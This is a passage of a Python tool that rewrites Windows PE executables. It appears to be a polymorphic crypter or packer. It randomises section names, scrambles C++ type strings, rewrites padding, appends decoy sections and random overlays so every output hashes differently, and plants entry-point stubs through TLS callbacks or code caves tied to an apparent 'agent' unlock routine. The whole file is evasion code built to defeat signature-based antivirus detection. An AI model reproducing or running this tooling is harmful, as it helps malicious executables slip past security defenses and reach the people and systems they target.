            name = _rand_name(rng, rng.randint(4, 7))
            cookie_rva = _align(_image_end_rva(pe), pe.OPTIONAL_HEADER.SectionAlignment or 0x1000)
            if _append_section(blob, pe, name, payload, _cookie_chars(rng)):
                pe2 = _parse(blob)
                last = pe2.sections[-1]
                planted_rva = int(last.VirtualAddress) + prefix
                planted_off = int(last.PointerToRawData) + prefix
                if int(last.VirtualAddress) == cookie_rva and _finish_cookie(
                    blob, pe2, rng, oep, enc_len, xor_key, xor_add, kind, planted_rva, planted_off
                ):
                    planted = True
                    mode = "tls-sec"
                    if rng.random() < (0.15 if _MORPH_LEVEL <= 1 else 0.55 if _MORPH_LEVEL == 2 else 0.9):
                        junk = _cookie_pad(rng, magic, rng.randint(64, 480))
                        if _append_section(blob, pe2, _rand_name(rng, rng.randint(4, 7)), junk, _decoy_chars(rng)):
                            mode = "tls-sec2"
                    pe2.close()
                else:
                    if planted_off >= 0 and planted_off + 4 <= len(blob):
                        blob[planted_off : planted_off + 4] = b"\x00\x00\x00\x00"
                    pe2.close()
        if planted:
            return mode
        pe = _parse(blob)

    # Fallback only if cookie unlock cannot be installed — do not encrypt.
    cave = cave_x or _find_cave(pe, 80, executable=True)
    if cave and cave["size"] >= 48:
        stub = _build_computed_oep(rng, int(cave["rva"]), oep)
        if len(stub) <= int(cave["size"]):
            _plant_bytes(blob, int(cave["off"]), stub)
            used_end = (int(cave["rva"]) - int(cave["sec"].VirtualAddress)) + len(stub)
            _grow_virtual_size(blob, cave["sec"], used_end)
            struct.pack_into("<I", blob, _opt_off(pe) + 16, int(cave["rva"]))
            return "computed-cave"

    if _NO_SECTIONS:
        return "skip"
    stub = _build_computed_oep(rng, 0, oep)
    name = _rand_name(rng, rng.randint(4, 6))
    pad_stub = stub + bytes(rng.getrandbits(8) for _ in range(rng.randint(16, 48)))
    if not _append_section(blob, pe, name, pad_stub, SCN_CODE_RX):
        return "skip"
    pe2 = _parse(blob)
    last = pe2.sections[-1]
    stub_rva = int(last.VirtualAddress)
    raw = int(last.PointerToRawData)
    stub = _build_computed_oep(rng, stub_rva, oep)
    if raw < 0x200 or raw + len(stub) > len(blob):
        pe2.close()
        return "skip"
    _plant_bytes(blob, raw, stub)
    struct.pack_into("<I", blob, _opt_off(pe2) + 16, stub_rva)
    pe2.close()
    return "computed-sec"


def _install_oep_stub(blob: bytearray, pe: pefile.PE, rng: random.Random) -> bool:
    return _install_oep_tls(blob, pe, rng, True) != "skip"


def _install_tls_poly(blob: bytearray, pe: pefile.PE, rng: random.Random) -> bool:
    # Unlock lives in C++ TLS (agent_oep_unlock). This only checks the directory exists.
    return _tls_info(blob, pe) is not None


def _rename_sections(blob: bytearray, pe: pefile.PE, rng: random.Random) -> None:
    hdr_end = max(int(pe.OPTIONAL_HEADER.SizeOfHeaders), 0x200)
    for sec in pe.sections:
        raw_name = bytes(sec.Name).split(b"\x00", 1)[0]
        if raw_name in KEEP_SECTION_NAMES or raw_name.startswith(b".CRT") or raw_name.startswith(b".tls"):
            continue
        off = sec.get_file_offset()
        if off < 0x80 or off + 8 > hdr_end or off + 8 > len(blob):
            continue
        new = _rand_name(rng, rng.randint(4, 7)).encode("ascii")[:8].ljust(8, b"\x00")
        blob[off : off + 8] = new


def _morph_cc_padding(blob: bytearray, pe: pefile.PE, rng: random.Random) -> int:
    n = 0
    hdr_end = max(int(pe.OPTIONAL_HEADER.SizeOfHeaders), 0x200)
    for sec in pe.sections:
        chars = int(sec.Characteristics)
        if (chars & 0x20000000) == 0:
            continue
        start = int(sec.PointerToRawData)
        size = int(sec.SizeOfRawData)
        if start < hdr_end or size <= 0 or start + size > len(blob):
            continue
        i = start
        end = start + size
        while i < end:
            if blob[i] != 0xCC:
                i += 1
                continue
            j = i
            while j < end and blob[j] == 0xCC:
                j += 1
            if j - i >= 3:
                for k in range(i, j):
                    blob[k] = 0x90 if rng.random() < 0.5 else 0xCC
                n += j - i
            i = j
    return n


def _add_section_or_overlay(
    blob: bytearray, seed: str, tag: str, size_lo: int, size_hi: int, chars: int
) -> bool:
    rng = _rng_tag(seed, tag)
    sz = rng.randint(size_lo, size_hi)
    data = bytes(rng.getrandbits(8) for _ in range(sz))
    name = _rand_name(rng, rng.randint(4, 7))
    pe = _parse(blob)
    ok = _append_section(blob, pe, name, data, chars)
    pe.close()
    if not ok:
        _append_overlay(blob, data)
    return ok


def _text_decoy(blob: bytearray, pe: pefile.PE, rng: random.Random) -> None:
    text = None
    for sec in pe.sections:
        if int(sec.Characteristics) & 0x20000000 and int(sec.PointerToRawData) > 0:
            text = sec
            break
    if text is None:
        return
    raw = int(text.PointerToRawData)
    sz = int(text.SizeOfRawData)
    if raw <= 0 or sz < 64 or raw + sz > len(blob):
        return
    take = min(sz, rng.randint(*( (512, 1536) if _MORPH_LEVEL <= 1 else (1024, 4096) if _MORPH_LEVEL == 2 else (2048, 8192) )))
    key = rng.randint(1, 255)
    enc = bytes((blob[raw + i] ^ ((key + i) & 0xFF)) for i in range(take))
    packed = bytes([key]) + enc
    _append_overlay(blob, packed)


def _cxx_rtti_name(s: bytes) -> bool:
    if s.startswith(b"*"):
        s = s[1:]
    if len(s) < 8:
        return False
    return (
        s.startswith(b"NSt")
        or s.startswith(b"St1")
        or s.startswith(b"St8")
        or s.startswith(b"St9")
        or s.startswith(b"N9__gnu")
        or s.startswith(b"N10__cxx")
        or s.startswith(b"N12_GLOBAL")
        or s.startswith(b"std::")
        or s.startswith(b"__gnu_cxx::")
        or s.startswith(b"terminate called")
        or s.startswith(b"random_device")
    )


def _scramble_cxx_rtti(blob: bytearray, pe: pefile.PE, rng: random.Random) -> int:
    n = 0
    hdr_end = max(int(pe.OPTIONAL_HEADER.SizeOfHeaders), 0x200)
    abc = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
    for sec in pe.sections:
        if int(sec.Characteristics) & 0x20000000:
            continue
        start = int(sec.PointerToRawData)
        size = int(sec.SizeOfRawData)
        if start < hdr_end or size <= 8 or start + size > len(blob):
            continue
        i = start
        end = start + size
        while i < end:
            if blob[i] < 32 or blob[i] > 126:
                i += 1
                continue
            j = i
            while j < end and 32 <= blob[j] <= 126:
                j += 1
            if blob[j : j + 1] == b"\x00" and _cxx_rtti_name(bytes(blob[i:j])):
                blob[i:j] = bytes(rng.choice(abc) for _ in range(j - i))
                n += 1
            i = j + 1
    return n


def _validate_pe(data: bytes) -> str | None:
    if len(data) < 0x40 or data[:2] != b"MZ":
        return "mz"
    e = struct.unpack_from("<I", data, 0x3C)[0]
    if e < 0x40 or e + 24 > len(data) or (e & 3) != 0:
        return "e_lfanew"
    if data[e : e + 4] != b"PE\x00\x00":
        return "pe_sig"
    try:
        pe = pefile.PE(data=data)
    except Exception as ex:
        return f"parse:{ex}"
    if pe.FILE_HEADER.Machine != 0x8664:
        pe.close()
        return "machine"
    ep = int(pe.OPTIONAL_HEADER.AddressOfEntryPoint)
    hit = False
    seen_va: list[tuple[int, int]] = []
    for i, sec in enumerate(pe.sections):
        va = int(sec.VirtualAddress)
        vs = max(int(sec.Misc_VirtualSize), 1)
        raw = int(sec.PointerToRawData)
        rsz = int(sec.SizeOfRawData)
        if raw > 0 and raw + rsz > len(data):
            pe.close()
            return f"raw_oob:{i}"
        if raw > 0 and raw < 0x40:
            pe.close()
            return f"raw_in_dos:{i}"
        for pva, pend in seen_va:
            if va < pend and va + vs > pva and raw > 0 and rsz > 0:
                # virtual overlap of mapped sections is fatal
                if int(sec.SizeOfRawData) > 0:
                    pe.close()
                    return f"va_overlap:{i}"
        seen_va.append((va, va + vs))
        if ep >= va and ep < va + vs:
            hit = True
            if rsz == 0 or raw == 0:
                pe.close()
                return "ep_empty_section"
    if not hit:
        pe.close()
        return "ep_unmapped"
    dd = pe.OPTIONAL_HEADER.DATA_DIRECTORY
    if len(dd) > IMAGE_DIRECTORY_ENTRY_IMPORT and dd[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress == 0:
        pe.close()
        return "no_imports"
    pe.close()
    return None


def _safe_overlay(src: bytes, seed: str) -> bytes:
    """Always-valid unique hash: overlay (+ harmless DOS stub if it still parses)."""
    blob = bytearray(src)
    rng = _rng_tag(seed, "fb")
    try:
        pe = _parse(blob)
        _wipe_rich(blob, rng)
        _morph_dos_stub(blob, rng)
        pe.close()
    except Exception:
        blob = bytearray(src)
    n = rng.randint(256, 900)
    extra = bytes(rng.getrandbits(8) for _ in range(n))
    tag = hashlib.sha256((seed + ":fb").encode()).digest()[:16]
    _append_overlay(blob, tag + extra)
    out = bytes(blob)
    err = _validate_pe(out)
    if err:
        blob = bytearray(src)
        _append_overlay(blob, tag + extra)
        out = bytes(blob)
        err = _validate_pe(out)
        if err:
            raise ValueError(f"overlay fallback invalid: {err}")
    return out


def _stamp_pe(blob: bytearray, pe: pefile.PE, rng: random.Random) -> None:
    off = int(pe.DOS_HEADER.e_lfanew) + 8
    if 0x80 <= off and off + 4 <= len(blob):
        struct.pack_into("<I", blob, off, rng.randint(0x58000000, 0x66000000))
    csum = _opt_off(pe) + 64
    if csum + 4 <= len(blob):
        struct.pack_into("<I", blob, csum, 0)


def morph_pe(
    src: bytes,
    seed: str,
    obfuscate: bool,
    mutate: bool,
    runtime: bool,
    tls: bool,
    oep: bool,
    level: int = 2,
    no_sections: bool = False,
) -> bytes:
    global _MORPH_LEVEL, _NO_SECTIONS
    _MORPH_LEVEL = 1 if level < 1 else 3 if level > 3 else int(level)
    _NO_SECTIONS = bool(no_sections)
    err = _validate_pe(src)
    if err:
        raise ValueError(f"input PE invalid: {err}")

    blob = bytearray(src)
    pe = _parse(blob)
    rng = _rng(seed)

    if mutate or obfuscate:
        _patch_hdr_noise(blob, pe, rng)
        _wipe_rich(blob, _rng_tag(seed, "rich"))
        _morph_dos_stub(blob, _rng_tag(seed, "dos"))
        _stamp_pe(blob, pe, _rng_tag(seed, "stamp"))
    else:
        struct.pack_into("<I", blob, _opt_off(pe) + 64, 0)
    pe.close()

    pe = _parse(blob)
    if mutate:
        _fill_section_slack(blob, pe, _rng_tag(seed, "slack"))
        _morph_cc_padding(blob, pe, _rng_tag(seed, "cc"))
    pe.close()

    oep_mode = "off"
    if oep or mutate or obfuscate:
        try:
            pe = _parse(blob)
            oep_mode = _install_oep_tls(blob, pe, _rng_tag(seed, "oep0"), tls, seed)
            pe.close()
        except Exception as ex:
            print(f"oep_skip {type(ex).__name__}: {ex}", file=sys.stderr)
            oep_mode = "skip"

    if obfuscate and _MORPH_LEVEL >= 2 and not _NO_SECTIONS:
        try:
            pe = _parse(blob)
            _text_decoy(blob, pe, _rng_tag(seed, "decoy"))
            pe.close()
        except Exception as ex:
            print(f"decoy_skip {type(ex).__name__}: {ex}", file=sys.stderr)

    if (mutate or runtime) and not _NO_SECTIONS:
        rng_ov = _rng_tag(seed, "ovl")
        n = rng_ov.randint(*( (128, 400) if _MORPH_LEVEL <= 1 else (256, 1024) if _MORPH_LEVEL == 2 else (768, 2200) ))
        extra = bytes(rng_ov.getrandbits(8) for _ in range(n))
        if runtime:
            tag = hashlib.sha256((seed + ":ovl").encode()).digest()
            ov = rng_ov.randint(0, 3)
            if ov == 0:
                extra = tag[:16] + extra
            elif ov == 1:
                extra = bytes(b ^ 0xA5 for b in tag[:16]) + extra
            elif ov == 2:
                extra = tag[::-1][:16] + extra
        _append_overlay(blob, extra)

    if mutate or obfuscate:
        try:
            pe = _parse(blob)
            _rename_sections(blob, pe, _rng_tag(seed, "ren"))
            _scramble_cxx_rtti(blob, pe, _rng_tag(seed, "rtti"))
            pe.close()
        except Exception as ex:
            print(f"layout_skip {type(ex).__name__}: {ex}", file=sys.stderr)

    out = bytes(blob)
    err = _validate_pe(out)
    if err:
        if _NO_SECTIONS:
            print(f"morph invalid ({err}), keep image", file=sys.stderr)
            blob = bytearray(src)
            try:
                pe = _parse(blob)
                _wipe_rich(blob, _rng_tag(seed, "rich"))
                _stamp_pe(blob, pe, _rng_tag(seed, "stamp"))
                pe.close()
            except Exception:
                blob = bytearray(src)
            morph_pe.last_mode = "inplace"
            return bytes(blob)
        print(f"morph invalid ({err}), overlay fallback", file=sys.stderr)
        out = _safe_overlay(src, seed)
        morph_pe.last_mode = "overlay"
        return out
    morph_pe.last_mode = oep_mode
    return out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--in", dest="inp", required=True)
    ap.add_argument("--out", dest="out", required=True)
    ap.add_argument("--seed", default="")
    ap.add_argument("--obfuscate", action="store_true")
    ap.add_argument("--mutate", action="store_true")
    ap.add_argument("--runtime", action="store_true")
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--oep", action="store_true")
    ap.add_argument("--morph-level", type=int, default=2)
    ap.add_argument("--obf-level", type=int, default=2)
    ap.add_argument("--no-sections", action="store_true")
    args = ap.parse_args()

    if not os.path.isfile(args.inp):
        print("input missing", file=sys.stderr)
        return 1

    seed = args.seed or hashlib.sha256(os.urandom(16)).hexdigest()[:16]
    raw = open(args.inp, "rb").read()
    if raw[:2] != b"MZ":
        print("not a PE", file=sys.stderr)
        return 1

    flags = [args.obfuscate, args.mutate, args.runtime, args.tls, args.oep]
    if not any(flags):
        open(args.out, "wb").write(raw)
        print(f"skip sha256={hashlib.sha256(raw).hexdigest()[:16]}")
        return 0

    try:
        out = morph_pe(
            raw, seed, args.obfuscate, args.mutate, args.runtime, args.tls, args.oep,
            max(args.morph_level, args.obf_level),
            no_sections=bool(args.no_sections),
        )
    except Exception as ex:
        print(f"morph_retry {type(ex).__name__}: {ex}", file=sys.stderr)
        try:
            out = _safe_overlay(raw, seed)
            print("morph_fallback=overlay")
        except Exception as ex2:
            print(f"morph_failed {type(ex2).__name__}: {ex2}", file=sys.stderr)
            return 1

    open(args.out, "wb").write(out)
    print(
        f"ok seed={seed[:16]} sha256={hashlib.sha256(out).hexdigest()[:16]} "
        f"size={len(out)} oep={getattr(morph_pe, 'last_mode', 'off')} tls={int(args.tls)}"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
